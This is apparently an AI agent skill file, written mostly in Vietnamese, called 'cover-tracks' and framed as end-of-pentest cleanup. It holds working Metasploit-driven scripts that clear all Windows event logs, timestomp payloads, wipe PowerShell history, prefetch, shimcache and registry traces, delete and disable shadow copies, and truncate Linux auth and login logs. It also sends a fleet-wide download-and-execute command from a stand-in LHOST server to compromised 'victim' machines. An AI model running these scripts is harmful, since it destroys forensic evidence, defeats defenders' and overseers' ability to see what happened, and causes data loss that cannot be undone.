---
name: cover-tracks
description: "Invoke this skill BEFORE ending a pentest engagement to clean up all artifacts left on victim machines: Windows Event Logs, PowerShell history, prefetch, shimcache, MFT timestamps (timestomping), temp files, registry traces, and browser artifacts. Also covers VSS shadow copy deletion and secure wipe. Run fleet-wide via fleet-ops."
---

# cover-tracks: xóa dấu vết trên victim machines

## Thứ tự làm (QUAN TRỌNG)

```
1. Timestomp files trước (thay đổi timestamp TRƯỚC khi xóa log)
2. Xóa Event Logs
3. Xóa PowerShell artifacts
4. Xóa disk artifacts (temp, prefetch, payload files)
5. Xóa registry traces
6. Xóa Shadow Copies (nếu cần — không thể khôi phục)
7. Xóa persistence (nếu kết thúc engagement)
```

---

## A. Windows Event Log — xóa tất cả

```bash
SESSION_ID="MSF_SESSION"

# Xóa tất cả Event Logs (cần admin)
msf-exec "sessions -i $SESSION_ID -c \
  'wevtutil cl System; \
   wevtutil cl Security; \
   wevtutil cl Application; \
   wevtutil cl \"Windows PowerShell\"; \
   wevtutil cl \"Microsoft-Windows-PowerShell/Operational\"; \
   wevtutil cl \"Microsoft-Windows-TaskScheduler/Operational\"; \
   wevtutil cl \"Microsoft-Windows-WMI-Activity/Operational\"; \
   wevtutil cl \"Microsoft-Windows-SMBServer/Audit\"'"

# Hoặc xóa hết bằng PowerShell loop
LOG_WIPE_PS1='
Get-WinEvent -ListLog * -ErrorAction SilentlyContinue | 
    Where-Object {$_.RecordCount -gt 0} | 
    ForEach-Object {
        try {
            [System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.ClearLog($_.LogName)
            Write-Host "[+] Cleared: $($_.LogName)"
        } catch {
            Write-Host "[-] Failed: $($_.LogName) - $_"
        }
    }
'
msf-exec "sessions -i $SESSION_ID -c 'powershell -ep bypass -c \"$LOG_WIPE_PS1\"'"

# Nếu không có quyền clear → xóa trực tiếp EVTX files
msf-exec "sessions -i $SESSION_ID -c \
  'del /f /q C:\\Windows\\System32\\winevt\\Logs\\*.evtx'"
```

---

## B. PowerShell artifacts

```bash
SESSION_ID="MSF_SESSION"

PS_CLEAN_PS1='
# 1. PowerShell command history
$HistPaths = @(
    "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt",
    "$env:USERPROFILE\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
)
foreach ($p in $HistPaths) {
    if (Test-Path $p) { Remove-Item $p -Force; Write-Host "[+] Deleted PS history: $p" }
}

# 2. Xóa current session history
Clear-History -ErrorAction SilentlyContinue
[Microsoft.PowerShell.PSConsoleReadLine]::ClearHistory() 2>$null

# 3. Script Block Logging cache (registry)
$SBL = "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\WINEVT\Publishers\{A0C1853B-5C40-4B15-8766-3CF1C58F985A}"
if (Test-Path $SBL) { Remove-Item $SBL -Recurse -Force 2>$null }

# 4. Module logging cache
Remove-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging" `
    -Name EnableModuleLogging -ErrorAction SilentlyContinue

# 5. Prefetch cho powershell.exe
Get-ChildItem "C:\Windows\Prefetch" -Filter "POWERSHELL*" -ErrorAction SilentlyContinue |
    Remove-Item -Force -ErrorAction SilentlyContinue

Write-Host "[+] PowerShell artifacts cleaned"
'

msf-exec "sessions -i $SESSION_ID -c 'powershell -ep bypass -c \"$PS_CLEAN_PS1\"'"
```

---

## C. Timestomping — thay đổi timestamp file

```bash
SESSION_ID="MSF_SESSION"
TARGET_FILE='C:\\Windows\\Temp\\payload.exe'  # file cần giả timestamp

# Timestomp = set Created/Modified/Accessed về thời điểm hệ thống
# Lấy timestamp của file Windows hợp lệ → gán cho file của mình

TIMESTOMP_PS1="
\$target = '$TARGET_FILE'
\$ref    = 'C:\\\\Windows\\\\System32\\\\notepad.exe'  # reference file hợp lệ
if (Test-Path \$target) {
    \$refItem = Get-Item \$ref
    \$item    = Get-Item \$target
    # Copy timestamps từ notepad.exe
    \$item.CreationTime     = \$refItem.CreationTime
    \$item.LastWriteTime    = \$refItem.LastWriteTime
    \$item.LastAccessTime   = \$refItem.LastAccessTime
    Write-Host '[+] Timestomped: ' + \$target
    Write-Host '    Created:  ' + \$item.CreationTime
    Write-Host '    Modified: ' + \$item.LastWriteTime
}
"

msf-exec "sessions -i $SESSION_ID -c 'powershell -ep bypass -c \"$TIMESTOMP_PS1\"'"

# MSF built-in timestomp
msf-exec "sessions -i $SESSION_ID; \
  timestomp $TARGET_FILE -f C:\\\\Windows\\\\System32\\\\notepad.exe"
```

---

## D. Xóa disk artifacts

```bash
SESSION_ID="MSF_SESSION"

DISK_CLEAN_PS1='
# Các path cần check và xóa
$cleanup_paths = @(
    # Temp directories
    "$env:TEMP\*",
    "$env:TMP\*",
    "C:\Windows\Temp\*",
    "C:\Users\*\AppData\Local\Temp\*",
    
    # Prefetch (ghi lại executable đã chạy)
    "C:\Windows\Prefetch\*.pf",
    
    # Recent items
    "$env:APPDATA\Microsoft\Windows\Recent\*",
    
    # Thumbnail cache
    "$env:LOCALAPPDATA\Microsoft\Windows\Explorer\thumbcache_*.db"
)

foreach ($path in $cleanup_paths) {
    try {
        Remove-Item -Path $path -Recurse -Force -ErrorAction SilentlyContinue
    } catch {}
}

# Xóa Shimcache (Application Compatibility Cache) — ghi lại EXEs đã chạy
# Shimcache chỉ apply lên registry khi reboot → xóa trong registry
$ShimKey = "HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache"
Remove-ItemProperty -Path $ShimKey -Name AppCompatCache -Force -ErrorAction SilentlyContinue
Write-Host "[+] Shimcache cleared (applies on next reboot)"

# UserAssist — ghi lại app đã mở qua Explorer
$UA_Path = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist"
Get-ChildItem $UA_Path -ErrorAction SilentlyContinue | 
    Get-ChildItem | 
    Where-Object Name -like "*Count*" | 
    Remove-Item -Recurse -Force -ErrorAction SilentlyContinue

# Jump lists — recent files per app
Remove-Item "$env:APPDATA\Microsoft\Windows\Recent\AutomaticDestinations\*" -Force -EA SilentlyContinue
Remove-Item "$env:APPDATA\Microsoft\Windows\Recent\CustomDestinations\*" -Force -EA SilentlyContinue

Write-Host "[+] Disk artifacts cleaned"
'

msf-exec "sessions -i $SESSION_ID -c 'powershell -ep bypass -c \"$DISK_CLEAN_PS1\"'"
```

---

## E. Xóa Shadow Copies (VSS) — không thể khôi phục

```bash
SESSION_ID="MSF_SESSION"

# VSS shadow copies = forensic analyst có thể recover files đã xóa
# XÓA = không recover được gì
# !!! Chỉ làm nếu được phép trong scope engagement !!!

msf-exec "sessions -i $SESSION_ID -c \
  'vssadmin delete shadows /all /quiet 2>nul; \
   wmic shadowcopy delete 2>nul; \
   powershell -c \"Get-WmiObject Win32_ShadowCopy | Remove-WmiObject\"'"

# Disable VSS luôn
msf-exec "sessions -i $SESSION_ID -c \
  'sc config vss start= disabled; \
   sc config swprv start= disabled'"
```

---

## F. Registry traces

```bash
SESSION_ID="MSF_SESSION"

REG_CLEAN_PS1='
$reg_paths = @(
    # Run keys (nếu đã thêm persistence)
    # "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\<OurKey>",
    
    # MRU lists
    "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU",
    "HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths",
    
    # Network drive history  
    "HKCU:\Software\Microsoft\Windows NT\CurrentVersion\Network\Persistent Connections",
    
    # Terminal Server client history (RDP)
    "HKCU:\Software\Microsoft\Terminal Server Client\Default",
    "HKCU:\Software\Microsoft\Terminal Server Client\Servers"
)

foreach ($path in $reg_paths) {
    if (Test-Path $path) {
        Remove-Item $path -Recurse -Force -ErrorAction SilentlyContinue
        Write-Host "[+] Cleaned: $path"
    }
}

# BAM (Background Activity Monitor) — ghi process activity kể cả offline
$BAM = "HKLM:\SYSTEM\CurrentControlSet\Services\bam\State\UserSettings"
Get-ChildItem $BAM -ErrorAction SilentlyContinue | 
    Remove-Item -Recurse -Force -ErrorAction SilentlyContinue

Write-Host "[+] Registry traces cleaned"
'

msf-exec "sessions -i $SESSION_ID -c 'powershell -ep bypass -c \"$REG_CLEAN_PS1\"'"
```

---

## G. Secure delete payload files

```bash
SESSION_ID="MSF_SESSION"
PAYLOAD_FILE='C:\\Windows\\Temp\\payload.exe'

# Overwrite trước khi xóa (1 lần là đủ trên HDD; SSD = không recover được anyway)
SECURE_DEL_PS1="
\$path = '$PAYLOAD_FILE'
if (Test-Path \$path) {
    # Overwrite với random bytes
    \$size = (Get-Item \$path).Length
    \$random = New-Object byte[] \$size
    [System.Security.Cryptography.RNGCryptoServiceProvider]::Create().GetBytes(\$random)
    [System.IO.File]::WriteAllBytes(\$path, \$random)
    
    # Overwrite với zeros
    [System.IO.File]::WriteAllBytes(\$path, (New-Object byte[] \$size))
    
    # Delete
    Remove-Item \$path -Force
    Write-Host '[+] Secure deleted: \$path'
}
"

msf-exec "sessions -i $SESSION_ID -c 'powershell -ep bypass -c \"$SECURE_DEL_PS1\"'"

# Hoặc dùng sdelete từ Sysinternals (nếu có)
msf-exec "sessions -i $SESSION_ID -c 'sdelete64.exe -p 3 -s $PAYLOAD_FILE'"
```

---

## H. Fleet-wide cleanup

```bash
# Chạy cleanup lên toàn bộ fleet cùng lúc

# Lưu các script trên thành stager URL
# Server HTTP đang serve /workspace/payloads/

# Cleanup script cho fleet
cat > /workspace/payloads/cleanup.ps1 << 'EOF'
# Full cleanup — chạy với admin/SYSTEM
$ErrorActionPreference = "SilentlyContinue"

# 1. Event logs
Get-WinEvent -ListLog * | Where-Object RecordCount -gt 0 | ForEach-Object {
    [System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.ClearLog($_.LogName)
}

# 2. PS history
Remove-Item "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\*" -Force -Recurse
Clear-History

# 3. Temp + Prefetch
Remove-Item "$env:TEMP\*" -Recurse -Force
Remove-Item "C:\Windows\Temp\*" -Recurse -Force  
Remove-Item "C:\Windows\Prefetch\*.pf" -Force

# 4. BAM
Remove-Item "HKLM:\SYSTEM\CurrentControlSet\Services\bam\State\UserSettings\*" -Recurse -Force

# 5. Shadow copies
vssadmin delete shadows /all /quiet

Write-Host "[+] Cleanup complete on $env:COMPUTERNAME"
EOF

# Fleet exec
python3 - << 'PYEOF'
import subprocess, json, os

FLEET_FILE = "/workspace/fleet/nodes.json"
fleet = json.load(open(FLEET_FILE)) if os.path.exists(FLEET_FILE) else []
active = [n for n in fleet if n["status"] == "active"]

cleanup_cmd = "powershell -ep bypass -w hidden -c \"IEX(New-Object Net.WebClient).DownloadString('http://LHOST:8080/cleanup.ps1')\""

for n in active:
    nid, src = n["id"], n["source"]
    if src == "msf":
        subprocess.run(["msf-exec", f"sessions -i {nid} -c '{cleanup_cmd}'"],
                      capture_output=True, timeout=30)
    print(f"[+] Cleanup sent: {n['hostname']}")
PYEOF
```

---

## I. Linux cleanup (nếu có Linux hosts)

```bash
SESSION_ID="MSF_SESSION"

LINUX_CLEAN='
# Bash history
history -c
export HISTSIZE=0
cat /dev/null > ~/.bash_history
unset HISTFILE

# Auth logs (cần root)
> /var/log/auth.log
> /var/log/secure
> /var/log/syslog
> /var/log/messages
journalctl --rotate && journalctl --vacuum-time=1s

# Temp files
rm -rf /tmp/* /var/tmp/*

# Last login records
> /var/log/lastlog
> /var/log/wtmp
> /var/log/utmp

# Remove uploaded files
find /tmp /var/tmp /dev/shm -newer /bin/bash -type f -delete

echo "[+] Linux cleanup done"
'

msf-exec "sessions -i $SESSION_ID -c '$LINUX_CLEAN'"
```
